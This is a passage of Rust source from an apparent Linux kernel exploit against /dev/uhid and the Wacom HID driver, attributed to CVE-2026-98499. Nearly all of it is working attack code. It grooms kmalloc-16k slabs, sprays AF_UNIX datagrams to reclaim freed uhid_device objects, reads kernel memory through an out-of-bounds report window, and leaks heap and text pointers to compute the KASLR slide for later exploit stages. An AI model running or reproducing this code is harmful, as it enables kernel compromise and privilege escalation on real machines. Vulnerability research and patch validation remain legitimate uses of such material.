            let mut pairs: Vec<(UnixDatagram, UnixDatagram)> = Vec::new();
            for _ in 0..8 {
                if let Ok((tx, rx)) = UnixDatagram::pair() {
                    let _ = tx.set_nonblocking(true);
                    for _ in 0..14 {
                        if tx.send(&payload).is_err() {
                            break;
                        }
                    }
                    pairs.push((tx, rx));
                }
            }
            while !stop.load(Ordering::Relaxed) {
                thread::sleep(Duration::from_millis(20));
            }
            pairs
        }));
    }
    thread::sleep(Duration::from_millis(400));

    let mut hits = 0;
    for (k, i, off) in cands {
        if let Ok(id) = rid(i) {
            let v = multi_read_word_checked(&mut a, id, hb_id, Duration::from_millis(100))
                .unwrap_or(0);
            if v == MARK {
                hits += 1;
                println!("MARKER HIT k={k} off=0x{off:x} addr=0x{:016x}", u.wrapping_add(off));
            }
        }
    }
    println!("spray_all marker hits={hits}");
    stop.store(true, Ordering::Relaxed);
    for h in handles {
        let _ = h.join();
    }
    a.close();
    Ok(())
}

/// 16 KiB reclaim experiment: trace the victim uhid_device (req 9248),
/// destroy it, spray AF_UNIX datagrams whose skb data lands in kmalloc-16k,
/// and check whether the freed pointer is reused in the second trace window.
pub fn reclaim16() -> io::Result<()> {
    use std::os::unix::net::UnixDatagram;
    extern "C" {
        fn sched_setaffinity(pid: i32, cpusetsize: usize, mask: *const u64) -> i32;
    }
    let mask: u64 = 1;
    unsafe { sched_setaffinity(0, 8, &mask) };

    crate::trace::enable_kmem()?;
    crate::trace::reset();
    crate::trace::kick();
    crate::trace::start()?;
    let mut fd = uhid::open()?;
    let ev = Event::create2(
        "reclaim16-victim",
        "",
        "reclaim16-victim",
        &hid::leak_descriptor(2284),
        uhid::BUS_USB,
        WACOM_VID,
        0x2acc,
        0,
        0,
    );
    uhid::send(&mut fd, &ev)?;
    let started = pump_until_start(&mut fd, Duration::from_millis(2000));
    let _ = crate::trace::stop();
    let _ = crate::trace::disable_kmem();
    let a1 = crate::trace::read_allocs();
    let mut victims = Vec::new();
    for x in a1.iter().filter(|x| x.req == 9248) {
        victims.push(x.ptr);
        println!("victim alloc: ptr=0x{:016x} cpu={} alloc={}", x.ptr, x.cpu, x.alloc);
    }
    if victims.is_empty() {
        let _ = uhid::send(&mut fd, &Event::destroy());
        return Err(io::Error::new(io::ErrorKind::NotFound, "no req=9248 allocation"));
    }
    let vptr = victims[0];
    println!("victim=0x{vptr:016x} started={}", started.is_ok());

    // Second window: destroy the victim and spray 16k skb data.
    crate::trace::enable_kmem()?;
    crate::trace::reset();
    crate::trace::kick();
    crate::trace::start()?;
    let _ = uhid::send(&mut fd, &Event::destroy());
    drop(fd);
    sleep(Duration::from_millis(200));
    let mut pairs: Vec<(UnixDatagram, UnixDatagram)> = Vec::new();
    let payload = vec![0x42u8; 9000];
    let mut sent = 0;
    for _ in 0..48 {
        if let Ok((tx, rx)) = UnixDatagram::pair() {
            let _ = tx.set_nonblocking(true);
            for _ in 0..23 {
                if tx.send(&payload).is_err() {
                    break;
                }
                sent += 1;
            }
            pairs.push((tx, rx));
        }
    }
    let _ = crate::trace::stop();
    let _ = crate::trace::disable_kmem();
    let a2 = crate::trace::read_allocs();
    let freed = a2.iter().find(|x| x.ptr == vptr && x.req == 0 && x.alloc == 0);
    let reused = a2.iter().find(|x| x.ptr == vptr && x.alloc >= 8192);
    println!("spray sent={sent}");
    match freed {
        Some(x) => println!("kfree victim: cpu={} site=0x{:016x}", x.cpu, x.call_site),
        None => println!("kfree victim: no event in window"),
    }
    match reused {
        Some(x) => println!(
            "REUSED victim ptr: req={} alloc={} cpu={} site=0x{:016x}",
            x.req, x.alloc, x.cpu, x.call_site
        ),
        None => println!("victim ptr not reused by this spray"),
    }
    let mut n16 = 0;
    for x in a2.iter().filter(|x| x.alloc == 16384) {
        n16 += 1;
        if n16 <= 8 {
            println!("  16k alloc: ptr=0x{:016x} req={} cpu={} site=0x{:016x}", x.ptr, x.req, x.cpu, x.call_site);
        }
    }
    println!("16k allocations in window: {n16}");
    drop(pairs);
    Ok(())
}

/// Hook experiment: find a neighbouring uhid_device inside the anchor's
/// window, destroy all neighbours, spray 16k skb data with a marker from
/// every CPU, then read the marker back through the window. Reproduces the
/// "controlled object in the read window" primitive end to end.
pub fn hook_scan(attempts: usize) -> io::Result<()> {
    use std::os::unix::net::UnixDatagram;
    use std::sync::atomic::{AtomicBool, Ordering};
    use std::sync::Arc;
    use std::thread;
    const MARK: u32 = 0xdead_beef;
    extern "C" {
        fn sched_setaffinity(pid: i32, cpusetsize: usize, mask: *const u64) -> i32;
    }

    let mut indices: Vec<u16> = vec![1096, 1097, 2288];
    let mk = |off: u64| ((off - 0x58) / 4) as u16;
    let mut slot_waitq = [0u16; 2];
    let mut slot_mark = [[0u16; 4]; 2];
    for k in 1..=2usize {
        let base = (k as u64) << 14;
        let iw = mk(base + 0x1178);
        slot_waitq[k - 1] = iw;
        let ms = [mk(base + 0x40), mk(base + 0x44), mk(base + 0x48), mk(base + 0x4c)];
        slot_mark[k - 1] = ms;
        for i in [iw, ms[0], ms[1], ms[2], ms[3]] {
            if !indices.contains(&i) {
                indices.push(i);
            }
        }
    }
    let rid = |want: u16| -> io::Result<u8> {
        indices
            .iter()
            .position(|&x| x == want)
            .map(|p| (p + 1) as u8)
            .ok_or_else(|| io::Error::new(io::ErrorKind::Other, "missing id"))
    };
    let hb_id = rid(2288)?;
    for attempt in 0..attempts {
        let mut a = probe_multi(&indices)?;
        let lo = multi_read_word_checked(&mut a, rid(1096)?, hb_id, Duration::from_millis(100))?;
        let hi = multi_read_word_checked(&mut a, rid(1097)?, hb_id, Duration::from_millis(100))?;
        let u = (((hi as u64) << 32) | lo as u64).wrapping_sub(0x1178);

        let mut neigh = Vec::new();
        for n in 0..8 {
            let mut fd = uhid::open()?;
            let ev = Event::create2(
                &format!("wacom-hook-{n}"),
                "",
                &format!("wacom-hook-{n}"),
                &hid::leak_descriptor(2284),
                uhid::BUS_USB,
                WACOM_VID,
                0x2acc,
                0,
                0,
            );
            if uhid::send(&mut fd, &ev).is_ok()
                && pump_until_start(&mut fd, Duration::from_millis(2000)).is_ok()
            {
                neigh.push(fd);
            }
        }
        let mut found = Vec::new();
        for k in 1..=2usize {
            let wq = multi_read_word_checked(&mut a, rid(slot_waitq[k - 1])?, hb_id, Duration::from_millis(100))
                .unwrap_or(0);
            let want = (u + ((k as u64) << 14) + 0x1178) & 0xffffffff;
            if wq as u64 == want {
                found.push(k);
            }
        }
        println!("attempt={attempt} u=0x{u:016x} neighbours={} found_slots={found:?}", neigh.len());
        if found.is_empty() {
            for mut fd in neigh {
                let _ = uhid::send(&mut fd, &Event::destroy());
            }
            a.close();
            continue;
        }
        for mut fd in neigh {
            let _ = uhid::send(&mut fd, &Event::destroy());
        }
        sleep(Duration::from_millis(150));

        let stop = Arc::new(AtomicBool::new(false));
        let mut handles = Vec::new();
        for cpu in 0..8usize {
            let stop = stop.clone();
            handles.push(thread::spawn(move || {
                let mask: u64 = 1u64 << (cpu & 63);
                unsafe { sched_setaffinity(0, 8, &mask) };
                let mut payload = vec![0x41u8; 9000];
                payload[0..4].copy_from_slice(&MARK.to_le_bytes());
                let mut pairs = Vec::new();
                for _ in 0..8 {
                    if let Ok((tx, rx)) = UnixDatagram::pair() {
                        let _ = tx.set_nonblocking(true);
                        for _ in 0..14 {
                            if tx.send(&payload).is_err() {
                                break;
                            }
                        }
                        pairs.push((tx, rx));
                    }
                }
                while !stop.load(Ordering::Relaxed) {
                    thread::sleep(Duration::from_millis(20));
                }
                pairs
            }));
        }
        sleep(Duration::from_millis(400));

        let mut hits = 0;
        for &k in &found {
            for (j, &mi) in slot_mark[k - 1].iter().enumerate() {
                let v = multi_read_word_checked(&mut a, rid(mi)?, hb_id, Duration::from_millis(100))
                    .unwrap_or(0);
                if v == MARK {
                    hits += 1;
                    let off = ((k as u64) << 14) + [0x40u64, 0x44, 0x48, 0x4c][j];
                    println!("MARKER HIT slot={k} off=0x{off:x} addr=0x{:016x}", u.wrapping_add(off));
                }
            }
        }
        println!("attempt={attempt} marker hits={hits}");
        stop.store(true, Ordering::Relaxed);
        for h in handles {
            let _ = h.join();
        }
        a.close();
        if hits > 0 {
            return Ok(());
        }
    }
    Err(io::Error::new(io::ErrorKind::NotFound, "no marker in window"))
}

/// Open two /dev/uhid descriptors back to back, then create a multi-report
/// anchor on each. The uhid_device (16 KiB) is allocated at open(), so the
/// two objects should occupy the two slots of one kmalloc-16k slab.
pub fn two_open_scan() -> io::Result<()> {
    let indices: Vec<u16> = vec![1096, 1097, 2288, 0x1448, 0x18ec, 0x0ffc, 0x0ffd, 0x1000];
    let rid = |want: u16| -> io::Result<u8> {
        indices
            .iter()
            .position(|&x| x == want)
            .map(|p| (p + 1) as u8)
            .ok_or_else(|| io::Error::new(io::ErrorKind::Other, "missing id"))
    };
    let hb_id = rid(2288)?;
    let desc = hid::leak_multi_descriptor(&indices);
    let product = 0x2200u32 + indices[0] as u32;

    let mut fd_a = uhid::open()?;
    let mut fd_b = uhid::open()?; // back-to-back 16 KiB allocations

    let before_a = evdev::list_events();
    uhid::send(&mut fd_a, &Event::create2("wacom-two-a", "", "wacom-two-a", &desc, uhid::BUS_USB, WACOM_VID, product, 0, 0))?;
    let node_a = evdev::find_new_event(&before_a, Duration::from_millis(3000))
        .ok_or_else(|| io::Error::new(io::ErrorKind::NotFound, "no node a"))?;
    let evfd_a = evdev::open_event(&node_a)?;
    pump_until_start(&mut fd_a, Duration::from_millis(3000))?;

    let before_b = evdev::list_events();
    uhid::send(&mut fd_b, &Event::create2("wacom-two-b", "", "wacom-two-b", &desc, uhid::BUS_USB, WACOM_VID, product, 0, 0))?;
    let node_b = evdev::find_new_event(&before_b, Duration::from_millis(3000))
        .ok_or_else(|| io::Error::new(io::ErrorKind::NotFound, "no node b"))?;
    let evfd_b = evdev::open_event(&node_b)?;
    pump_until_start(&mut fd_b, Duration::from_millis(3000))?;

    let (name_a, drv_a) = evdev::identify(&node_a);
    let (name_b, drv_b) = evdev::identify(&node_b);
    let mut a = Anchor { fd: fd_a, evfd: evfd_a, node: node_a, name: name_a, driver: drv_a };
    let mut b = Anchor { fd: fd_b, evfd: evfd_b, node: node_b, name: name_b, driver: drv_b };

    let read_base = |x: &mut Anchor| -> io::Result<u64> {
        let ll = multi_read_word_checked(x, rid(1096)?, hb_id, Duration::from_millis(100))?;
        let hh = multi_read_word_checked(x, rid(1097)?, hb_id, Duration::from_millis(100))?;
        Ok((((hh as u64) << 32) | ll as u64).wrapping_sub(0x1178))
    };
    let ua = read_base(&mut a).unwrap_or(0);
    let ub = read_base(&mut b).unwrap_or(0);
    println!("two-open ua=0x{ua:016x} ub=0x{ub:016x} delta=0x{:x}", if ub > ua { ub - ua } else { ua - ub });
    let a_low = ua < ub && ub - ua == 0x4000;
    let b_low = ub < ua && ua - ub == 0x4000;
    if !a_low && !b_low {
        println!("not adjacent");
        a.close();
        b.close();
        return Ok(());
    }
    let (low_u, high_u) = if a_low { (ua, ub) } else { (ub, ua) };
    fn report_id(indices: &[u16], want: u16) -> io::Result<u8> {
        indices
            .iter()
            .position(|&x| x == want)
            .map(|p| (p + 1) as u8)
            .ok_or_else(|| io::Error::new(io::ErrorKind::Other, "missing id"))
    }
    fn do_reads(
        low: &mut Anchor,
        high_fd: &mut std::fs::File,
        high_u: u64,
        indices: &[u16],
        hb_id: u8,
    ) -> io::Result<()> {
        let payload = [1u8, 0x01, 0x11, 0x22, 0x33, 0x44];
        let _ = uhid::send(high_fd, &Event::input2(&payload, payload.len()));
        sleep(Duration::from_millis(20));
        let rd = |low: &mut Anchor, want: u16| -> u32 {
            match report_id(indices, want) {
                Ok(id) => multi_read_word_checked(low, id, hb_id, Duration::from_millis(100))
                    .unwrap_or(0),
                Err(_) => 0,
            }
        };
        let waitq = rd(low, 0x1448);
        let selfp = rd(low, 0x18ec);
        let hlo = rd(low, 0x0ffc);
        let hhi = rd(low, 0x0ffd);
        let marker = rd(low, 0x1000);
        let nhid = ((hhi as u64) << 32) | hlo as u64;
        let waitq_ok = waitq as u64 == ((high_u + 0x1178) & 0xffffffff);
        let self_ok = selfp as u64 == ((high_u + 0x2408) & 0xffffffff);
        let heap_hid = (hhi >> 24) == 0xff && (((hhi >> 16) & 0xff) & 0xf0) == 0x80;
        let marker_ok = marker == 0x44332211;
        println!(
            "ADJACENT waitq=0x{waitq:08x}({waitq_ok}) self=0x{selfp:08x}({self_ok}) hid=0x{nhid:016x}(heap={heap_hid}) marker=0x{marker:08x}({marker_ok})"
        );
        Ok(())
    }
    if a_low {
        do_reads(&mut a, &mut b.fd, ub, &indices, hb_id)?;
    } else {
        do_reads(&mut b, &mut a.fd, ua, &indices, hb_id)?;
    }
    a.close();
    b.close();
    Ok(())
}

/// Open K /dev/uhid descriptors back to back (each open allocates the
/// 16 KiB uhid_device), then create a multi-report anchor on every fd.
/// Among K consecutive allocations some pair must share a slab; read the
/// higher object's fields and marker through the lower one's window.
pub fn multi_open_scan(k: usize, pre: usize, keep_pre: bool) -> io::Result<()> {
    // Optional pre-grooming: consume fragmented kmalloc-16k free slots.
    let mut pre_fds: Vec<std::fs::File> = Vec::new();
    for _ in 0..pre {
        if let Ok(f) = uhid::open() {
            if keep_pre {
                pre_fds.push(f);
            }
        }
    }
    if pre > 0 {
        println!("pre-groom opens={pre} keep={keep_pre}");
    }

    let indices: Vec<u16> = vec![1096, 1097, 2288, 0x1448, 0x18ec, 0x0ffc, 0x0ffd, 0x1000];
    let rid = |want: u16| -> io::Result<u8> {
        indices
            .iter()
            .position(|&x| x == want)
            .map(|p| (p + 1) as u8)
            .ok_or_else(|| io::Error::new(io::ErrorKind::Other, "missing id"))
    };
    let hb_id = rid(2288)?;
    let desc = hid::leak_multi_descriptor(&indices);
    let product = 0x2200u32 + indices[0] as u32;

    let mut fds = Vec::new();
    for _ in 0..k.max(2) {
        match uhid::open() {
            Ok(f) => fds.push(f),
            Err(_) => break,
        }
    }
    let mut anchors: Vec<Anchor> = Vec::new();
    for (n, mut fd) in fds.into_iter().enumerate() {
        let before = evdev::list_events();
        let ev = Event::create2(
            &format!("wacom-mo-{n}"),
            "",
            &format!("wacom-mo-{n}"),
            &desc,
            uhid::BUS_USB,
            WACOM_VID,
            product,
            0,
            0,
        );
        if uhid::send(&mut fd, &ev).is_err() {
            continue;
        }
        let node = match evdev::find_new_event(&before, Duration::from_millis(3000)) {
            Some(v) => v,
            None => continue,
        };
        let evfd = match evdev::open_event(&node) {
            Ok(v) => v,
            Err(_) => continue,
        };
        if pump_until_start(&mut fd, Duration::from_millis(3000)).is_err() {
            continue;
        }
        let (name, driver) = evdev::identify(&node);
        anchors.push(Anchor { fd, evfd, node, name, driver });
    }
    let mut bases = Vec::new();
    for a in anchors.iter_mut() {
        let ll = multi_read_word_checked(a, rid(1096)?, hb_id, Duration::from_millis(100));
        let hh = multi_read_word_checked(a, rid(1097)?, hb_id, Duration::from_millis(100));
        let u = match (ll, hh) {
            (Ok(l), Ok(h)) => (((h as u64) << 32) | l as u64).wrapping_sub(0x1178),
            _ => 0,
        };
        bases.push(u);
    }
    for (i, u) in bases.iter().enumerate() {
        println!("mo[{i}] u=0x{u:016x}");
    }
    let mut pair: Option<(usize, usize)> = None;
    for i in 0..bases.len() {
        for j in 0..bases.len() {
            if i != j && bases[i] != 0 && bases[j] != 0 && bases[j] == bases[i].wrapping_add(0x4000) {
                pair = Some((i, j));
                break;
            }
        }
        if pair.is_some() {
            break;
        }
    }
    let (li, hi) = match pair {
        Some(v) => v,
        None => {
            for mut a in anchors {
                a.close();
            }
            drop(pre_fds);
            return Err(io::Error::new(io::ErrorKind::NotFound, "no adjacent pair"));
        }
    };
    let low_u = bases[li];
    let high_u = bases[hi];
    println!("PAIR low[{li}]=0x{low_u:016x} high[{hi}]=0x{high_u:016x}");
    let high_anchor = anchors.swap_remove(hi);
    let low_index = if hi < li { li - 1 } else { li };
    {
        let low = &mut anchors[low_index];
        let mut high_fd = high_anchor.fd;
        let payload = [1u8, 0x01, 0x11, 0x22, 0x33, 0x44];
        let _ = uhid::send(&mut high_fd, &Event::input2(&payload, payload.len()));
        sleep(Duration::from_millis(20));
        let rd = |low: &mut Anchor, want: u16| -> u32 {
            match rid(want) {
                Ok(id) => multi_read_word_checked(low, id, hb_id, Duration::from_millis(100))
                    .unwrap_or(0),
                Err(_) => 0,
            }
        };
        let waitq = rd(low, 0x1448);
        let selfp = rd(low, 0x18ec);
        let hlo = rd(low, 0x0ffc);
        let hhi = rd(low, 0x0ffd);
        let marker = rd(low, 0x1000);
        let nhid = ((hhi as u64) << 32) | hlo as u64;
        let waitq_ok = waitq as u64 == ((high_u + 0x1178) & 0xffffffff);
        let self_ok = selfp as u64 == ((high_u + 0x2408) & 0xffffffff);
        let heap_hid = (hhi >> 24) == 0xff && (((hhi >> 16) & 0xff) & 0xf0) == 0x80;
        let marker_ok = marker == 0x44332211;
        println!(
            "window: waitq=0x{waitq:08x}({waitq_ok}) self=0x{selfp:08x}({self_ok}) hid=0x{nhid:016x}(heap={heap_hid}) marker=0x{marker:08x}({marker_ok})"
        );
        drop(high_fd);
    }
    for mut a in anchors {
        a.close();
    }
    Ok(())
}

/// Retrying variant of multi_open_scan: each attempt opens K /dev/uhid fds,
/// creates a multi-report anchor on each, and looks for a 0x4000-apart pair.
/// On a hit it keeps the lower anchor, destroys the higher one, sprays 16 KiB
/// skb data with a marker at payload offset 0x18 (window slot+0x58) from every
/// CPU, then reads the marker back through the lower anchor's window.
pub fn multi_open_hook(k: usize, pre: usize, keep_pre: bool, attempts: usize) -> io::Result<()> {
    use std::os::unix::net::UnixDatagram;
    use std::sync::atomic::{AtomicBool, Ordering};
    use std::sync::Arc;
    use std::thread;
    const MARK: u32 = 0xdead_beef;
    extern "C" {
        fn sched_setaffinity(pid: i32, cpusetsize: usize, mask: *const u64) -> i32;
    }
    let mask: u64 = 1;
    unsafe { sched_setaffinity(0, 8, &mask) };

    let mut pre_fds: Vec<std::fs::File> = Vec::new();
    for _ in 0..pre {
        if let Ok(f) = uhid::open() {
            if keep_pre {
                pre_fds.push(f);
            }
        }
    }
    if pre > 0 {
        println!("pre-groom opens={pre} keep={keep_pre}");
    }

    let indices: Vec<u16> = vec![1096, 1097, 2288, 0x1448, 0x18ec, 0x0ffc, 0x0ffd, 0x1000, 0x1001];
    let rid = |want: u16| -> io::Result<u8> {
        indices
            .iter()
            .position(|&x| x == want)
            .map(|p| (p + 1) as u8)
            .ok_or_else(|| io::Error::new(io::ErrorKind::Other, "missing id"))
    };
    let hb_id = rid(2288)?;
    let desc = hid::leak_multi_descriptor(&indices);
    let product = 0x2200u32 + indices[0] as u32;

    for attempt in 0..attempts.max(1) {
        let mut fds = Vec::new();
        for _ in 0..k.max(2) {
            match uhid::open() {
                Ok(f) => fds.push(f),
                Err(_) => break,
            }
        }
        let mut anchors: Vec<Anchor> = Vec::new();
        for (n, mut fd) in fds.into_iter().enumerate() {
            let before = evdev::list_events();
            let ev = Event::create2(
                &format!("wacom-mh-{n}"),
                "",
                &format!("wacom-mh-{n}"),
                &desc,
                uhid::BUS_USB,
                WACOM_VID,
                product,
                0,
                0,
            );
            if uhid::send(&mut fd, &ev).is_err() {
                continue;
            }
            let node = match evdev::find_new_event(&before, Duration::from_millis(3000)) {
                Some(v) => v,
                None => continue,
            };
            let evfd = match evdev::open_event(&node) {
                Ok(v) => v,
                Err(_) => continue,
            };
            if pump_until_start(&mut fd, Duration::from_millis(3000)).is_err() {
                continue;
            }
            let (name, driver) = evdev::identify(&node);
            anchors.push(Anchor { fd, evfd, node, name, driver });
        }
        let mut bases = Vec::new();
        for a in anchors.iter_mut() {
            let ll = multi_read_word_checked(a, rid(1096)?, hb_id, Duration::from_millis(100));
            let hh = multi_read_word_checked(a, rid(1097)?, hb_id, Duration::from_millis(100));
            let u = match (ll, hh) {
                (Ok(l), Ok(h)) => (((h as u64) << 32) | l as u64).wrapping_sub(0x1178),
                _ => 0,
            };
            bases.push(u);
        }
        let mut pair: Option<(usize, usize)> = None;
        for i in 0..bases.len() {
            for j in 0..bases.len() {
                if i != j && bases[i] != 0 && bases[j] == bases[i].wrapping_add(0x4000) {
                    pair = Some((i, j));
                    break;
                }
            }
            if pair.is_some() {
                break;
            }
        }
        let (li, hi) = match pair {
            Some(v) => v,
            None => {
                println!("attempt={attempt} anchors={} no pair", anchors.len());
                for mut a in anchors {
                    a.close();
                }
                continue;
            }
        };
        let low_u = bases[li];
        let high_u = bases[hi];
        println!("attempt={attempt} PAIR low[{li}]=0x{low_u:016x} high[{hi}]=0x{high_u:016x}");
        let high_anchor = anchors.swap_remove(hi);
        let low_index = if hi < li { li - 1 } else { li };
        {
            let low = &mut anchors[low_index];
            let mut high_fd = high_anchor.fd;
            let rd = |low: &mut Anchor, want: u16| -> u32 {
                match rid(want) {
                    Ok(id) => multi_read_word_checked(low, id, hb_id, Duration::from_millis(100))
                        .unwrap_or(0),
                    Err(_) => 0,
                }
            };
            // 1) field + input_buf marker read while the high object is alive
            let payload = [1u8, 0x01, 0x11, 0x22, 0x33, 0x44];
            let _ = uhid::send(&mut high_fd, &Event::input2(&payload, payload.len()));
            sleep(Duration::from_millis(20));
            let waitq = rd(low, 0x1448);
            let selfp = rd(low, 0x18ec);
            let hlo = rd(low, 0x0ffc);
            let hhi = rd(low, 0x0ffd);
            let marker = rd(low, 0x1000);
            let nhid = ((hhi as u64) << 32) | hlo as u64;
            println!(
                "alive: waitq=0x{waitq:08x}({}) self=0x{selfp:08x}({}) hid=0x{nhid:016x} marker=0x{marker:08x}({})",
                waitq as u64 == ((high_u + 0x1178) & 0xffffffff),
                selfp as u64 == ((high_u + 0x2408) & 0xffffffff),
                marker == 0x44332211
            );
            // 2) destroy the high anchor and reclaim its slot with 16k skb data
            let _ = uhid::send(&mut high_fd, &Event::destroy());
            drop(high_fd);
            sleep(Duration::from_millis(150));
            let stop = Arc::new(AtomicBool::new(false));
            let mut handles = Vec::new();
            for cpu in 0..8usize {
                let stop = stop.clone();
                handles.push(thread::spawn(move || {
                    let mask: u64 = 1u64 << (cpu & 63);
                    unsafe { sched_setaffinity(0, 8, &mask) };
                    let mut p = vec![0x41u8; 9000];
                    p[0x18..0x1c].copy_from_slice(&MARK.to_le_bytes());
                    p[0..4].copy_from_slice(&MARK.to_le_bytes());
                    let mut pairs = Vec::new();
                    for _ in 0..8 {
                        if let Ok((tx, rx)) = UnixDatagram::pair() {
                            let _ = tx.set_nonblocking(true);
                            for _ in 0..14 {
                                if tx.send(&p).is_err() {
                                    break;
                                }
                            }
                            pairs.push((tx, rx));
                        }
                    }
                    while !stop.load(Ordering::Relaxed) {
                        thread::sleep(Duration::from_millis(20));
                    }
                    pairs
                }));
            }
            sleep(Duration::from_millis(400));
            let m0 = rd(low, 0x1000);
            let m1 = rd(low, 0x1001);
            let hit = m0 == MARK || m1 == MARK;
            println!(
                "reclaim: slot+0x58=0x{m0:08x} slot+0x5c=0x{m1:08x} marker_hit={hit}"
            );
            stop.store(true, Ordering::Relaxed);
            for h in handles {
                let _ = h.join();
            }
            for mut a in anchors {
                a.close();
            }
            drop(pre_fds);
            if hit {
                return Ok(());
            }
            return Err(io::Error::new(io::ErrorKind::Other, "pair found but slot not reclaimed"));
        }
    }
    drop(pre_fds);
    Err(io::Error::new(io::ErrorKind::NotFound, "no adjacent pair in attempts"))
}

/// Word indices used by the CVE-2026-98499 read primitive:
/// 1096/1097 -> uhid->waitq.head.next (uhid + 0x1178)
/// 2288/2289 -> uhid->worker.func (uhid + 0x2418)
pub const IDX_HEAP_LO: u16 = 1096;
pub const IDX_HEAP_HI: u16 = 1097;
pub const IDX_WORKER_LO: u16 = 2288;
pub const IDX_WORKER_HI: u16 = 2289;

/// Link-time address of uhid_device_add_worker's CFI jump table entry for
/// the g142 6.12.58 build (link 0xffffffc080ea55a4). Override for another
/// vmlinux/profile.
pub const LINKED_WORKER_CFI_JT_G142: u64 = 0xffff_ffc0_80ea_55a4;

fn canonical_text(v: u64) -> bool {
    v != 0 && (v >> 48) == 0xffff
}

/// One-anchor KASLR + heap-base leak for downstream chains.
/// Reads both 32-bit halves of waitq.next and worker.func from the same
/// anchor, validates the heap base alignment (page aligned, low 12 bits
/// 0x178), the text pointer's canonical form and a 2 MiB aligned slide.
/// Returns (slide, uhid_base, worker_func). Retries with fresh anchors.
pub fn kaslr_slide(link: u64) -> io::Result<(u64, u64, u64)> {
    // Profile-driven anchor indices (waitq is head.next, +8 from the BTF
    // wait_queue_head base): 6.18 (0x1170, worker 0x23F0) and
    // 6.6 (0x1178, worker 0x2400) differ from the g142 constants.
    let prof = crate::profile::get();
    let wq = prof.uhid_waitq_off;
    let base = prof.uhid_read_base_off;
    let wq_idx = ((wq.wrapping_sub(base)) / 4) as u16;
    let worker_idx = ((prof.uhid_worker_off.wrapping_add(0x18).wrapping_sub(base)) / 4) as u16;
    let indices: Vec<u16> = vec![
        wq_idx,
        wq_idx.wrapping_add(1),
        worker_idx,
        worker_idx.wrapping_add(1),
    ];
    let rid = |want: u16| -> io::Result<u8> {
        indices
            .iter()
            .position(|&x| x == want)
            .map(|p| (p + 1) as u8)
            .ok_or_else(|| io::Error::new(io::ErrorKind::Other, "missing id"))
    };
    let hb_id = rid(worker_idx)?;
    let mut last = io::Error::new(io::ErrorKind::Other, "no leak attempt");
    for _ in 0..8 {
        let mut a = match probe_multi(&indices) {
            Ok(a) => a,
            Err(e) => {
                last = e;
                sleep(Duration::from_millis(120));
                continue;
            }
        };
        let res = (|| -> io::Result<(u64, u64)> {
            let hlo = multi_read_word_checked(&mut a, rid(wq_idx)?, hb_id, Duration::from_millis(100))?;
            let hhi = multi_read_word_checked(&mut a, rid(wq_idx.wrapping_add(1))?, hb_id, Duration::from_millis(100))?;
            let tlo = multi_read_word_checked(&mut a, rid(worker_idx)?, hb_id, Duration::from_millis(100))?;
            let thi = multi_read_word_checked(&mut a, rid(worker_idx.wrapping_add(1))?, hb_id, Duration::from_millis(100))?;
            Ok((
                ((hhi as u64) << 32) | hlo as u64,
                ((thi as u64) << 32) | tlo as u64,
            ))
        })();
        a.close();
        match res {
            Ok((heap, text)) => {
                let u = heap.wrapping_sub(wq);
                let slide = text.wrapping_sub(link);
                let heap_ok = (heap >> 48) == 0xffff && (heap & 0xfff) == (wq & 0xfff) && (u & 0xfff) == 0;
                let text_ok = canonical_text(text);
                let slide_ok = (slide & 0x1f_ffff) == 0 && slide != 0;
                if heap_ok && text_ok && slide_ok {
                    return Ok((slide, u, text));
                }
                last = io::Error::new(
                    io::ErrorKind::InvalidData,
                    format!("leak validation failed heap=0x{heap:016x} text=0x{text:016x} slide=0x{slide:x}"),
                );
            }
            Err(e) => last = e,
        }
        sleep(Duration::from_millis(120));
    }
    Err(last)
}
